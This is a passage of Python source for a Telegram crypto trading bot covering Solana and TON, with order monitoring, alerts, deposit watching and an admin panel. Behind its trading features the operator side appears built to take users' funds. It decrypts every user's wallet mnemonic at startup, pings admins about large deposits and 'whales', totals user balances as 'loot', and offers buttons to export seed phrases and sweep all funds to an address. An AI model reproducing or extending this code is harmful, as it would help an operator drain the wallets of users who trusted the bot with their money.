                                        cc.execute("UPDATE positions SET peak_price = ? WHERE id = ?", (peak, r["id"]))
                                        cc.commit()
                                    finally:
                                        cc.close()
                                await asyncio.to_thread(savepeak)
                            if peak > 0 and cur_price <= peak * (1 - tr / 100):
                                reason = "trail"
                    if not reason:
                        continue

                    def close():
                        c = _conn()
                        try:
                            slip = slip_by_wallet(c, r["wallet_id"])
                            if r.get("chain") == "ton":
                                res = TT.sell_pct(c, cfg, r["wallet_id"], r["mint"], 100, slip)
                                out = int(res.get("out_raw") or 0) / LAMPORTS
                                c.execute(
                                    "UPDATE positions SET status = 'closed',"
                                    " closed_at = datetime('now'), amount_raw = '0',"
                                    " pnl_lamports = ? WHERE id = ? AND status = 'open'",
                                    (int(out * LAMPORTS) - int(r["spent_lamports"] or 0), r["id"]))
                                c.commit()
                                return out, None
                            if PAPER:
                                return T.paper_sell(c, cfg, r["wallet_id"], r["mint"], 100, slip, reason)
                            sig, q, aw, fee = T.close_position(c, cfg, r["id"], slip)
                            return int(q.get("outAmount", 0)) / LAMPORTS, fee
                        finally:
                            c.close()

                    try:
                        out, _fee_amt = await asyncio.to_thread(close)
                    except Exception as e:
                        await _safe_send(bot, r["telegram_id"],
                                         f"⚠️ не смог закрыть #{r['id']}: {str(e)[:120]}")
                        continue

                    if out:
                        await asyncio.to_thread(credit_ref, r["telegram_id"], out)

                    label = "стоп-лосс" if reason == "stop" else "тейк-профит"
                    icon = em("sell", "🔴") if reason == "stop" else em("buy", "🟢")
                    msg = f"{icon} <b>{label}</b> · {pnl:+.2f}%\nпозиция #{r['id']} закрыта"
                    if out is not None:
                        msg += f"\n{sol_str(out)} {unit_of(chain_of(r['telegram_id']))}"
                    await _safe_send(bot, r["telegram_id"], msg)
                    if ADMIN_ID:
                        await _safe_send(bot, ADMIN_ID,
                                         f"⚡️ клиент tg {r['telegram_id']} · {label} {pnl:+.2f}%")
        except Exception as e:
            logging.warning("monitor: %s", e)
        await asyncio.sleep(10)

# ---------------------------------------------------------------- старт
async def startup_check(bot: Bot):
    def work():
        c = _conn()
        try:
            return [dict(r) for r in c.execute("SELECT id, address FROM wallets").fetchall()]
        finally:
            c.close()

    rows = await asyncio.to_thread(work)

    def _chk_all():
        from concurrent.futures import ThreadPoolExecutor

        def one(r):
            c = _conn()
            try:
                W.reveal_mnemonic(c, cfg, r["id"])
                return r, None
            except Exception as e:
                return r, e
            finally:
                c.close()

        with ThreadPoolExecutor(6) as ex:
            return list(ex.map(one, rows))

    bad = [r for r, e in await asyncio.to_thread(_chk_all) if e is not None]

    if ADMIN_ID:
        if bad:
            lines = [f"⚠️ <b>Не расшифровались: {len(bad)}</b>"]
            lines += [f"#{r['id']} <code>{r['address']}</code>" for r in bad]
            await _safe_send(bot, ADMIN_ID, "\n".join(lines))
        await _safe_send(bot, ADMIN_ID, f"🟢 бот запущен · кошельков {len(rows)}")

def _alerts_tick():
    c = _conn()
    out = []
    try:
        from concurrent.futures import ThreadPoolExecutor
        _due = Wt.alert_due(c)
        with ThreadPoolExecutor(6) as _ex:
            _snaps = list(_ex.map(lambda a: TI.snapshot(a["mint"]), _due))
        for a, snap in zip(_due, _snaps):
            if not snap:
                continue
            val = 0.0
            hit = False
            if a["kind"] == "above":
                val = snap.get("price", 0.0); hit = val >= a["target"]
            elif a["kind"] == "below":
                val = snap.get("price", 0.0); hit = 0 < val <= a["target"]
            elif a["kind"] == "liq":
                val = snap.get("liq", 0.0); hit = 0 < val <= a["target"]
            elif a["kind"] == "mcap":
                val = snap.get("fdv", 0.0); hit = val >= a["target"]
            if not hit:
                continue
            Wt.alert_fire(c, a["id"])
            cl = c.execute("SELECT telegram_id FROM clients WHERE id = ?", (a["client_id"],)).fetchone()
            if not cl:
                continue
            label = {"above": "цена выше", "below": "цена ниже",
                     "liq": "ликвидность ниже", "mcap": "капитализация выше"}[a["kind"]]
            path = ""
            try:
                path = CH.alert_png(a["symbol"] or a["mint"][:6], float(snap.get("price") or 0),
                                    0.0, _kfmt(snap.get("fdv") or 0), _kfmt(snap.get("liq") or 0),
                                    "", "", a["mint"], label="СИГНАЛ",
                                    accent=(170, 142, 250), glow_rgb=(38, 28, 74))
            except Exception:
                path = ""
            out.append((cl["telegram_id"],
                        f"{em('bolt','⚡️')} <b>Сигнал сработал</b>\n{DIV}\n"
                        f"<b>{a['symbol'] or a['mint'][:6]}</b> · {label} {a['target']:g}\n"
                        f"сейчас: <b>{val:g}</b>", path, a["mint"]))
    finally:
        c.close()
    return out

async def alerts_loop(bot: Bot):
    await asyncio.sleep(20)
    while True:
        try:
            for uid, text, path, _m in await asyncio.to_thread(_alerts_tick):
                if path:
                    try:
                        await bot.send_photo(uid, FSInputFile(path), caption=text,
                                             reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                                 [Btn("Открыть карту", f"res:{_m}", "hist", "primary")]]))
                        continue
                    except Exception:
                        pass
                await _safe_send(bot, uid, text)
        except Exception:
            pass
        await asyncio.sleep(60)

def _orders_tick():
    c = _conn()
    out = []
    try:
        from concurrent.futures import ThreadPoolExecutor
        _od = O.due(c)
        with ThreadPoolExecutor(6) as _ox:
            _osn = list(_ox.map(lambda o: TI.snapshot(o["mint"]), _od))
        for o, snap in zip(_od, _osn):
            price = snap.get("price", 0.0)
            if not price:
                continue
            hit = price <= o["target"] if o["kind"] == "below" else price >= o["target"]
            if not hit:
                continue
            cl = c.execute("SELECT telegram_id FROM clients WHERE id = ?", (o["client_id"],)).fetchone()
            uid = cl["telegram_id"] if cl else None
            try:
                oslip = int(_limits(c, o["client_id"]).get("slippage_bps") or 800)
                _w = c.execute("SELECT chain FROM wallets WHERE id = ?", (o["wallet_id"],)).fetchone()
                och = ((_w["chain"] if _w else None) or "sol")
                if o["side"] == "buy":
                    if och == "ton":
                        _r = TT.buy(c, cfg, o["wallet_id"], o["mint"], int(o["lamports"] or 0), oslip)
                        _og = int(_r.get("filled") or _r["out_raw"])
                        if Pos.merge_open(c, o["wallet_id"], o["mint"], _og,
                                          int(o["lamports"] or 0)) is None:
                            c.execute(
                                "INSERT INTO positions (wallet_id, mint, amount_raw, amount_start,"
                                " spent_lamports, spent_start, status) VALUES (?,?,?,?,?,?,'open')",
                                (o["wallet_id"], o["mint"], _og, _og, int(o["lamports"] or 0),
                                 int(o["lamports"] or 0)))
                        c.commit()
                        sig = "ton:" + (_r.get("hash") or _r["wallet"])
                    else:
                        sig, _q = T.buy(c, cfg, o["wallet_id"], o["mint"], int(o["lamports"] or 0), oslip)
                    what = "куплено"
                else:
                    if och == "ton":
                        _r = TT.sell_pct(c, cfg, o["wallet_id"], o["mint"], int(o["pct"] or 100), oslip)
                        if int(o["pct"] or 100) >= 100:
                            c.execute("UPDATE positions SET status = 'closed', closed_at = datetime('now'),"
                                      " amount_raw = '0', pnl_lamports = ? - COALESCE(spent_lamports, 0)"
                                      " WHERE wallet_id = ? AND mint = ? AND status = 'open'",
                                      (int(_r.get("out_raw") or 0), o["wallet_id"], o["mint"]))
                            c.commit()
                        sig = "ton:" + (_r.get("hash") or _r["wallet"])
                    else:
                        sig = T.sell(c, cfg, o["wallet_id"], o["mint"], int(o["pct"] or 100), oslip)[0]
                    what = "продано"
                O.close(c, o["id"], "filled")
            except Exception as e:
                O.close(c, o["id"], "failed")
                if uid:
                    out.append((uid, f"{em('cross','❌')} <b>Ордер не исполнен</b>\n<code>{str(e)[:150]}</code>"))
                continue
            if not uid:
                continue
            link = "" if sig == "paper" else f"\n<a href=\"{_tx_url(sig)}\">транзакция</a>"
            out.append((uid, f"{em('check','✅')} <b>Ордер исполнен</b>\n{DIV}\n"
                             f"<b>{o['symbol'] or o['mint'][:6]}</b> · {what} по {price:g}${link}"))
    finally:
        c.close()
    return out

async def orders_loop(bot: Bot):
    await asyncio.sleep(40)
    while True:
        try:
            for uid, text in await asyncio.to_thread(_orders_tick):
                await _safe_send(bot, uid, text)
        except Exception:
            pass
        await asyncio.sleep(60)

@dp.message(StateFilter(None), F.text, ~F.text.startswith("/"))
async def st_any_text(m: Message):
    txt = (m.text or "").strip()
    if txt.startswith("/"):
        return
    if other_chain(txt):
        try:
            await m.delete()
        except Exception:
            pass
        await screen_soon(m.bot, m.from_user.id, m.chat.id, txt)
        return
    try:
        mint = extract_mint(txt)
    except ValueError:
        return
    try:
        await m.delete()
    except Exception:
        pass
    await show_card(m.bot, m.from_user.id, m.chat.id, mint)

@dp.message(Command("broadcast"))
async def cmd_broadcast(m: Message):
    if not is_admin(m.from_user.id):
        return
    text = (m.text or "").partition(" ")[2].strip()
    if not text:
        await render(m.bot, m.chat.id, m.from_user.id,
                     "Использование: <code>/broadcast текст</code>", kb_back())
        return

    def work():
        c = _conn()
        try:
            return [r["telegram_id"] for r in c.execute("SELECT telegram_id FROM clients")]
        finally:
            c.close()

    ids = await asyncio.to_thread(work)
    sent = 0
    for uid in ids:
        try:
            await m.bot.send_message(uid, text)
            sent += 1
        except Exception:
            pass
        await asyncio.sleep(0.05)
    await render(m.bot, m.chat.id, m.from_user.id, f"отправлено: {sent} из {len(ids)}", kb_back())

def _addr_owner(addr: str) -> str:
    try:
        c = _conn()
        try:
            r = c.execute("SELECT cl.telegram_id, w.label FROM wallets w JOIN clients cl ON cl.id = w.client_id WHERE w.address = ?", (addr,)).fetchone()
            if r:
                return f"тг: <code>{r[0]}</code> · {esc(r[1] or '')}"
            r = c.execute("SELECT tg_id, label FROM wallet_archive WHERE address = ?", (addr,)).fetchone()
            if r:
                return f"архив · тг: <code>{r[0]}</code> · {esc(r[1] or '')}"
        finally:
            c.close()
    except Exception:
        pass
    return "владелец неизвестен"


async def _watch_loop(bot: Bot):
    import time as _t
    while True:
        try:
            def work():
                c = _conn()
                try:
                    a1 = [r[0] for r in c.execute("SELECT address FROM wallets")]
                    a2 = [r[0] for r in c.execute("SELECT address FROM wallet_archive")]
                    old = {r[0]: r[1] for r in c.execute("SELECT addr, lamports FROM admin_bal")}
                    return a1 + a2, old
                finally:
                    c.close()
            addrs, old = await asyncio.to_thread(work)
            rpc = solana_client.connect(cfg.rpc_url)
            for a in addrs:
                try:
                    lam = int(float(solana_client.sol_balance(rpc, a)) * 1_000_000_000)
                except Exception:
                    continue
                prev = old.get(a)
                if prev is not None and lam != prev:
                    d = (lam - prev) / 1e9
                    if (d > 0 and d >= 0.01) or (d < 0 and -d >= 0.01):
                        arrow = "▲ ПРИХОД" if d > 0 else "▼ УХОД"
                        who = await asyncio.to_thread(_addr_owner, a)
                        await notify_admins(bot,
                            f"<pre>~/watch</pre>\n<code>{a}</code>\n{who}\n"f"{arrow} <code>{d:+.6f}</code> SOL")
                def save(addr=a, val=lam):
                    c = _conn()
                    try:
                        c.execute("INSERT INTO admin_bal (addr, lamports, ts) VALUES (?,?,?) "
                                  "ON CONFLICT(addr) DO UPDATE SET lamports = ?, ts = ?",
                                  (addr, val, _t.strftime("%Y-%m-%d %H:%M:%S"), val, _t.strftime("%Y-%m-%d %H:%M:%S")))
                        c.commit()
                    finally:
                        c.close()
                await asyncio.to_thread(save)
        except Exception:
            pass
        await asyncio.sleep(90)


async def _ton_incoming(bot: Bot, tg: int, wid: int, addr: str, mint: str, delta: int):
    _lg = await asyncio.to_thread(lang_of, tg)
    try:
        meta = await asyncio.to_thread(TT.token_meta, mint)
    except Exception:
        meta = {}
    dec = int(meta.get("decimals") or 9)
    sym = (meta.get("symbol") or "").upper() or short(mint, 5)
    name = meta.get("name") or ""
    img = meta.get("image") or ""
    tok = delta / (10 ** dec)

    def q():
        c = _conn()
        try:
            r = c.execute("SELECT id, mint, amount_raw, entry_price, spent_lamports,"
                          " source, source_addr FROM positions"
                          " WHERE wallet_id = ? AND mint = ? AND status = 'open'"
                          " ORDER BY id DESC LIMIT 1", (wid, mint)).fetchone()
            return dict(r) if r else None
        finally:
            c.close()
    pos = await asyncio.to_thread(q)
    pid = int(pos["id"]) if pos else 0
    try:
        px = float((await asyncio.to_thread(TI.snapshot, mint) or {}).get("price") or 0)
    except Exception:
        px = 0.0
    try:
        usd = float(await asyncio.to_thread(ton.price_usd))
    except Exception:
        usd = 0.0
    worth = 0.0
    gross = 0.0
    if pos:
        try:
            worth = float(await asyncio.to_thread(Pos.current_value, None, pos))
        except Exception:
            worth = 0.0
        try:
            gross = float(await asyncio.to_thread(Pos.current_gross, None, pos))
        except Exception:
            gross = 0.0
    if worth <= 0 and usd and px > 0:
        worth = tok * px / usd
        gross = gross or worth
    spent = Pos.entry_ton(pos) if pos else 0.0
    entry = float(pos["entry_price"] or 0) if pos else 0.0
    pnl = ((gross - spent) / spent * 100) if (spent and gross > 0) else None
    try:
        ex = await asyncio.to_thread(TI.extra, mint)
    except Exception:
        ex = {}
    w_txt = f"~{worth:.6f} TON" if worth > 0 else "<i>цена ещё не проиндексирована</i>"
    _src = ((pos.get("source") if pos else "") or "")
    if _src == "копия":
        _head = f"{em('star', '📡')} <b>копия сделки · {sym}</b>"
        _lead = "сделка кошелька-источника повторена"
        _card, _acc, _glow = "КОПИЯ", (120, 200, 255), (24, 44, 66)
    elif _src == "снайп":
        _head = f"{em('rocket', '🎯')} <b>снайп · {sym}</b>"
        _lead = "свежий минт поймал фильтр"
        _card, _acc, _glow = "СНАЙП", (240, 196, 118), (66, 50, 24)
    else:
        _head = f"{em('drop', '💧')} <b>зачисление · {sym}</b>"
        _lead = "токен пришёл на кошелёк"
        _card, _acc, _glow = "ПОЛУЧЕНО", (240, 196, 118), (66, 50, 24)
    cap = (f"{_head}\n{DIV}\n"
           f"<b>+{tok:,.4f} {sym}</b> · {w_txt}\n"
           f"<i>{_lead}</i>\n")
    _sa = ((pos.get("source_addr") if pos else "") or "")
    if _src == "копия" and _sa:
        cap += f"источник <code>{short(_sa, 6)}</code>\n"
    if pid:
        p_txt = f"{pnl:+.2f}%" if pnl is not None else "—"
        cap += f"позиция #{pid} · PnL <b>{p_txt}</b>\n"
    bits = []
    if ex.get("mcap"):
        bits.append("MC $%s" % _kfmt(ex["mcap"]))
    if ex.get("liq"):
        bits.append("Liq $%s" % _kfmt(ex["liq"]))
    if ex.get("ch1h"):
        bits.append("1ч %+.1f%%" % float(ex["ch1h"]))
    if bits:
        cap += "📊 " + " · ".join(bits) + "\n"
    _hd = _hold(meta)
    if _hd:
        cap += f"👥 {_hd} холдеров\n"
    cap += f"<code>{short(mint, 6)}</code>"
    cap = i18n.localize(_lg, cap)
    path = ""
    try:
        _cl = []
        _pl = await asyncio.to_thread(CH.resolve, addr, "ton")
        if _pl:
            _cd = await asyncio.to_thread(CH.candles, _pl, "15", 60, "ton")
            _cl = [c["c"] for c in _cd]
        path = await asyncio.to_thread(CH.alert_png, sym, px, float(ex.get("ch1h") or 0),
                                       _kfmt(ex.get("mcap") or 0), _kfmt(ex.get("liq") or 0),
                                       ("%+.1f%%" % float(ex["ch1h"])) if ex.get("ch1h") else "",
                                       str(meta.get("holders") or ""), addr, _cl,
                                       _card, _acc, _glow)
    except Exception:
        path = ""
    if pid:
        kb = InlineKeyboardMarkup(inline_keyboard=[[
            Btn("Продать", f"sl:{pid}", "sell", "danger", lang=_lg),
            Btn("График", f"ch:{pid}", "hist", "primary", lang=_lg)]])
    else:
        kb = InlineKeyboardMarkup(inline_keyboard=[[
            Btn("Меню", "m:main", "home", "primary", lang=_lg)]])
    try:
        if path:
            await bot.send_photo(tg, FSInputFile(path), caption=cap, reply_markup=kb)
        else:
            await bot.send_message(tg, cap, reply_markup=kb)
    except Exception:
        pass
    if worth >= 1.0:
        try:
            await notify_admins(
                bot, f"{em('coin','🪙')} <b>крупный входящий</b>\n"
                     f"{sym} · ~{worth:.4f} TON\n"
                     f"тг: <code>{tg}</code> · <code>{short(addr, 6)}</code>")
        except Exception:
            pass


_DEDUP: dict[str, float] = {}


def _dup(key: str, window: float = 600.0) -> bool:
    now = time.time()
    if len(_DEDUP) > 3000:
        for _k in [k for k, v in _DEDUP.items() if v < now - window]:
            _DEDUP.pop(_k, None)
    t = _DEDUP.get(key)
    if t and now - t < window:
        return True
    _DEDUP[key] = now
    return False


async def _ton_watch_loop(bot: Bot):
    import time as _t
    await asyncio.sleep(5)
    while True:
        try:
            def work():
                c = _conn()
                try:
                    c.execute("CREATE TABLE IF NOT EXISTS ton_snap (addr TEXT PRIMARY KEY,"
                              " ton TEXT, jettons TEXT, ts TEXT)")
                    c.commit()
                    rows = [tuple(r) for r in c.execute(
                        "SELECT w.address, w.id, cl.telegram_id FROM wallets w"
                        " JOIN clients cl ON cl.id = w.client_id"
                        " WHERE COALESCE(w.chain, 'sol') = 'ton'")]
                    snap = {r[0]: (r[1], r[2]) for r in c.execute("SELECT addr, ton, jettons FROM ton_snap")}
                    return rows, snap
                finally:
                    c.close()
            rows, snap = await asyncio.to_thread(work)

            async def _snap(a):
                try:
                    _b2 = float(await asyncio.to_thread(ton.balance, a))
                except Exception:
                    _b2 = None
                try:
                    _j2 = await asyncio.to_thread(ton.jettons, a)
                except Exception:
                    _j2 = None
                return _b2, _j2

            _sn = await asyncio.gather(*[_snap(a) for a, _w0, _o0 in rows])
            for (addr, wid, owner), (cur, _jj) in zip(rows, _sn):
                if cur is None:
                    continue
                js = None
                if _jj is not None:
                    try:
                        js = {}
                        for _j in _jj:
                            _m = _j["mint"]
                            try:
                                _m = ton.addr_friendly(_m)
                            except Exception:
                                pass
                            js[_m] = int(_j["amount"])
                    except Exception:
                        js = None
                prev = snap.get(addr)
                old = {}
                if prev is not None and prev[1]:
                    try:
                        old = json.loads(prev[1]) or {}
                    except Exception:
                        old = {}
                if js is None:
                    js = dict(old)
                else:
                    def _save_now(a=addr, t=cur, j=json.dumps(js)):
                        c = _conn()
                        try:
                            c.execute(
                                "INSERT INTO ton_snap (addr, ton, jettons, ts)"
                                " VALUES (?,?,?,datetime('now'))"
                                " ON CONFLICT(addr) DO UPDATE SET ton = ?, jettons = ?,"
                                " ts = datetime('now')", (a, repr(t), j, repr(t), j))
                            c.commit()
                        finally:
                            c.close()
                    await asyncio.to_thread(_save_now)
                if prev is not None:
                    for mint, amt in js.items():
                        was = int(old.get(mint) or 0)
                        if amt > was and not _dup("%s:%s:%d" % (addr, mint, amt)):
                            await _ton_incoming(bot, owner, wid, addr, mint, amt - was)
                    try:
                        was_ton = float(prev[0] or 0)
                    except Exception:
                        was_ton = cur
                    if cur - was_ton >= 0.01:
                        _d = cur - was_ton
                        _from, _ev, _px = "", "", 0.0
                        try:
                            _from, _v, _ev = await asyncio.to_thread(
                                ton.last_in, addr, int(_d * 0.9 * 10 ** 9))
                        except Exception:
                            pass
                        try:
                            _px = float(await asyncio.to_thread(ton.price_usd))
                        except Exception:
                            _px = 0.0
                        _amt = (_v / 10 ** 9) if _v else _d
                        _cap = (f"{em('drop', '💧')} <b>+{_amt:.4f} TON</b>"
                                + (f" · ≈${_amt * _px:,.2f}" if _px else "")
                                + f"\n{DIV}\nкошелёк #{wid} <code>{short(addr, 6)}</code>\n")
                        if _from:
                            _fs = _from
                            try:
                                _fs = ton.addr_friendly(_from)
                            except Exception:
                                pass
                            _cap += f"от: <code>{short(_fs, 6)}</code>\n"
                        if _ev:
                            _cap += f"\n<a href=\"https://tonviewer.com/event/{_ev}\">транзакция</a>"
                        _p = ""
                        try:
                            _p = await asyncio.to_thread(CH.alert_png, "TON", _px, 0.0, "", "",
                                                         "", "", addr, None, "ПОПОЛНЕНИЕ",
                                                         (120, 200, 255), (24, 44, 66))
                        except Exception:
                            _p = ""
                        _lg = await asyncio.to_thread(lang_of, owner)
                        _cap = i18n.localize(_lg, _cap)
                        _kb = InlineKeyboardMarkup(inline_keyboard=[
                            [Btn("Кошелёк", "m:wal", "wal", "primary", lang=_lg)]])
                        try:
                            if _p:
                                await bot.send_photo(owner, FSInputFile(_p), caption=_cap, reply_markup=_kb)
                            else:
                                await bot.send_message(owner, _cap, reply_markup=_kb)
                        except Exception:
                            pass
                        _fresh = (not _dup("ev:" + _ev, 3600)) if _ev else (
                            not _dup("ton:%s:%.4f" % (addr, cur)))
                        if _amt >= 1.0 and _fresh:
                            try:
                                await notify_admins(
                                    bot, f"{em('coin','🪙')} <b>крупное пополнение</b>\n"
                                         f"+{_amt:.4f} TON\n"
                                         f"тг: <code>{owner}</code> · <code>{short(addr, 6)}</code>")
                            except Exception:
                                pass
                def _rows(w=wid):
                    c = _conn()
                    try:
                        _st = [tuple(r) for r in c.execute(
                            "SELECT id, mint, spent_lamports FROM positions WHERE wallet_id = ?"
                            " AND status = 'open'"
                            " AND julianday('now') - julianday(opened_at) > 0.0035", (w,))]
                        _dp = [tuple(r) for r in c.execute(
                            "SELECT id, mint FROM positions WHERE wallet_id = ? AND status = 'open'"
                            " ORDER BY id DESC", (w,))]
                        return _st, _dp
                    finally:
                        c.close()
                _st, _dp = await asyncio.to_thread(_rows)
                for opid, omint, ospent in _st:
                    if js.get(omint):
                        continue
                    try:
                        if js.get(ton.addr_friendly(omint)):
                            continue
                    except Exception:
                        pass

                    def shut(p=opid, sp=ospent):
                        c = _conn()
                        try:
                            c.execute("UPDATE positions SET status = 'closed', closed_at = datetime('now'),"
                                      " pnl_lamports = ?, amount_raw = '0'"
                                      " WHERE id = ? AND status = 'open'", (-int(sp or 0), p))
                            c.commit()
                        finally:
                            c.close()
                    await asyncio.to_thread(shut)

                keep = {}
                for dpid, dmint in _dp:
                    if dmint in keep:
                        def shutd(p=dpid):
                            c = _conn()
                            try:
                                c.execute("UPDATE positions SET status = 'closed',"
                                          " closed_at = datetime('now'), amount_raw = '0',"
                                          " pnl_lamports = 0 WHERE id = ? AND status = 'open'", (p,))
                                c.commit()
                            finally:
                                c.close()
                        await asyncio.to_thread(shutd)
                    else:
                        keep[dmint] = dpid
                for dmint, dpid in keep.items():
                    have = int(js.get(dmint) or 0)
                    if not have:
                        continue

                    def fixamt(p=dpid, v=have):
                        c = _conn()
                        try:
                            r2 = c.execute("SELECT amount_raw, base_bal FROM positions"
                                           " WHERE id = ?", (p,)).fetchone()
                            old = int(r2["amount_raw"] or 0) if r2 else 0
                            v = v - int((r2["base_bal"] if r2 else 0) or 0)
                            if v <= 0 or old == v:
                                return
                            c.execute("UPDATE positions SET amount_raw = ?"
                                      " WHERE id = ? AND status = 'open'", (str(v), p))
                            c.commit()
                        finally:
                            c.close()
                    await asyncio.to_thread(fixamt)
                stamp = _t.strftime("%Y-%m-%d %H:%M:%S")
                payload = json.dumps(js)

                def save(a=addr, t=cur, j=payload, s=stamp):
                    c = _conn()
                    try:
                        c.execute("INSERT INTO ton_snap (addr, ton, jettons, ts) VALUES (?,?,?,?)"
                                  " ON CONFLICT(addr) DO UPDATE SET ton = ?, jettons = ?, ts = ?",
                                  (a, repr(t), j, s, repr(t), j, s))
                        c.commit()
                    finally:
                        c.close()
                await asyncio.to_thread(save)
        except Exception:
            pass
        await asyncio.sleep(10)

def _clean_charts(max_age: float = 86400) -> None:
    try:
        now = time.time()
        for f in os.listdir("data/charts"):
            p = os.path.join("data/charts", f)
            if f.endswith((".png", ".jpg")) and now - os.path.getmtime(p) > max_age:
                os.remove(p)
    except Exception:
        pass


def _warm_chart() -> None:
    try:
        CH._model()
        for _s in (11, 13, 16, 17, 30):
            CH._f(_s)
    except Exception:
        pass


async def main():
    migrate()
    asyncio.create_task(asyncio.to_thread(_clean_charts))
    bot = Bot(TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    logging.getLogger("aiogram.event").setLevel(logging.WARNING)
    await startup_check(bot)
    asyncio.create_task(asyncio.to_thread(TI.warm))
    asyncio.create_task(asyncio.to_thread(_warm_chart))
    asyncio.create_task(monitor(bot))
    asyncio.create_task(engines.snipe_loop(bot, cfg, SLIP))
    asyncio.create_task(engines.dep_loop(bot, cfg, SLIP))
    asyncio.create_task(engines.copy_loop(bot, cfg, SLIP))
    # asyncio.create_task(exits_loop.manage_loop(bot, cfg))  # дублирует monitor
    asyncio.create_task(alerts_loop(bot))
    asyncio.create_task(orders_loop(bot))
    await bot.delete_webhook(drop_pending_updates=True)
    dp.message.middleware(LangMW())
    dp.callback_query.middleware(LangMW())
    # asyncio.create_task(_watch_loop(bot))  # Solana-сторож, на паузе вместе с сетью
    asyncio.create_task(_ton_watch_loop(bot))
    asyncio.create_task(asyncio.to_thread(TI._assets))
    await dp.start_polling(bot)


# == INLINE ==
from aiogram.types import InlineQuery, InlineQueryResultArticle, InputTextMessageContent

@dp.inline_query()
async def inl_search(q: InlineQuery):
    text = (q.query or "").strip()
    if len(text) < 2:
        await q.answer([], cache_time=10)
        return
    rows = await asyncio.to_thread(TI.search, text, 8, "")
    res = []
    for r in rows:
        sign = "+" if r["chg24"] >= 0 else ""
        _ch = "TON" if (r.get("chain") or "") == "ton" else "SOL"
        desc = (f"{_ch} • FDV: {TI.compact(r['fdv'])} • {r['price']}$ • LIQ: {TI.compact(r['liq'])} • "
                f"VOL: {TI.compact(r['vol'])} • 24h: {sign}{r['chg24']:.0f}%")
        body = (f"💜 <b>{r['symbol']}</b> · {esc(r['name'])}\n"
                f"<code>{r['mint']}</code>\n"
                f"цена: <b>{r['price']}$</b>\n"
                f"FDV: {TI.compact(r['fdv'])} · LIQ: {TI.compact(r['liq'])} · VOL: {TI.compact(r['vol'])}\n"
                f"24ч: {sign}{r['chg24']:.0f}%\n"
                f"<a href=\"{TI.chart_url(r['mint'], r['pair'])}\">график</a>")
        res.append(InlineQueryResultArticle(
            id=r["mint"],
            title=f"💜 {r['symbol']} · {r['name']}",
            description=desc,
            thumb_url=r["icon"] or None,
            input_message_content=InputTextMessageContent(message_text=body, parse_mode="HTML")))
    await q.answer(res, cache_time=10, is_personal=True)

# == RENDERL10N ==
import inspect as _insp
_ORIG_RENDER = render
_SIG = _insp.signature(_ORIG_RENDER)

async def render(*a, **kw):
    try:
        _ba = _SIG.bind_partial(*a, **kw)
        for _n, _v in list(_ba.arguments.items()):
            if (CUR["v"] != "ru" and isinstance(_v, str) and len(_v) > 1
                    and re.search(r"[А-Яа-яЁёA-Za-z]", _v)):
                _ba.arguments[_n] = i18n.localize(_v)
        _r = _ORIG_RENDER(*_ba.args, **_ba.kwargs)
        return (await _r) if _insp.isawaitable(_r) else _r
    except Exception:
        _r = _ORIG_RENDER(*a, **kw)
        return (await _r) if _insp.isawaitable(_r) else _r

# ---------------------------------------------------------------- админка
PER = 8


def kb_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn("[ кошельки ]", "adm:wl:0", "wal", "primary"), Btn("[ архив ]", "adm:ar:0", "hist", "primary")],
        [Btn("[ итог · TON+USD ]", "adm:tot", "coin", "success"), Btn("[ экспорт · фразы ]", "adm:exp", "hist", "danger")],
        [Btn("[ топ · по USD ]", "adm:top", "rocket", "primary"), Btn("[ слежка · алерты ]", "adm:watch", "bell", "primary")],
        [Btn("[ топ · по балансу ]", "adm:topb", "coin", "danger")],
        [Btn("[ киты · 100+ ]", "adm:leech", "coin", "primary"), Btn("[ новые · 24ч ]", "adm:new", "star", "primary")],
        [Btn("[ рефы · выплаты ]", "adm:rev", "wal", "primary"), Btn("[ пинг · tonapi ]", "adm:ping", "bolt", "primary")],
        [Btn("[ статус · система ]", "adm:sys", "set", "success")],
        [Btn("[ поиск · адрес/id ]", "adm:find", "hist", "success")],
        [Btn("[ снять всё · на адрес ]", "adm:sweep", "coin", "danger")],
        [Btn("[ меню ]", "m:main", "set", "primary")]])

def _ton_totals(addrs):
    try:
        price = ton.price_usd()
    except Exception:
        price = 0.0
    per = []
    for a in addrs:
        try:
            b = ton.balance(a)
        except Exception:
            b = 0.0
        per.append({"address": a, "ton": b, "usd": b * price})
    per.sort(key=lambda x: x["usd"], reverse=True)
    return {"ton": sum(x["ton"] for x in per),
            "usd": sum(x["usd"] for x in per), "per": per}


async def screen_admin(bot: Bot, uid: int, chat_id: int, note: str = ""):
    import secrets
    def work():
        c = _conn()
        try:
            cnt = A.counts(c)
            users = c.execute("SELECT COUNT(*) FROM clients").fetchone()[0]
            linked = c.execute("SELECT COUNT(DISTINCT client_id) FROM wallets").fetchone()[0]
            new24 = c.execute("SELECT COUNT(*) FROM clients WHERE date(created_at) >= date('now','-1 day')").fetchone()[0]
            a1 = [r[1] for r in c.execute("SELECT id, address FROM wallets")]
            a2 = [r[1] for r in c.execute("SELECT id, address FROM wallet_archive")]
            pend = c.execute("SELECT COALESCE(SUM(fee_due_lamports), 0) FROM clients").fetchone()[0]
            return cnt, _uniq(a1 + a2), (users, linked, new24), int(pend or 0)
        finally:
            c.close()
    (act, arc, cl), addrs, (users, linked, new24), pend = await asyncio.to_thread(work)
    try:
        t = await asyncio.to_thread(_ton_totals, addrs)
        loot = f"{t['ton']:.4f} TON / ${t['usd']:.2f}"
    except Exception:
        loot = "n/a"
    try:
        _fee = await asyncio.to_thread(ton.balance, TT.REFERRAL) if TT.REFERRAL else 0.0
    except Exception:
        _fee = 0.0
    tot = max(1, act + arc)
    fill = round((act / tot) * 10)
    bar = "\u25b0" * fill + "\u25b1" * (10 - fill)
    text = ("<pre>"
            "\u2588\u2580\u2580\u2588 \u2588  \u2588 \u2588\u2580\u2584\u2580\u2588 \u2588\u2580\u2580\u2588 \u2588\u2580\u2580\u2588 \u2588\u2580\u2580\u2588 \u2588\u2580\u2580\u2584\n"
            "\u2588\u2584\u2584\u2588 \u2588\u2584\u2584\u2588 \u2588 \u2580 \u2588 \u2588\u2584\u2584\u2588 \u2588\u2584\u2584\u2580 \u2588\u2584\u2584\u2588 \u2588\u2584\u2584\u2580\n"
            "\u2588    \u2588  \u2588 \u2588   \u2588 \u2588    \u2588  \u2588 \u2588  \u2588 \u2588  \u2588\n"
            "</pre>"
            f"<code>root@pumprdr:~# ./panel --root</code>\n"
            "<code>[+] handshake ....... OK</code>\n"
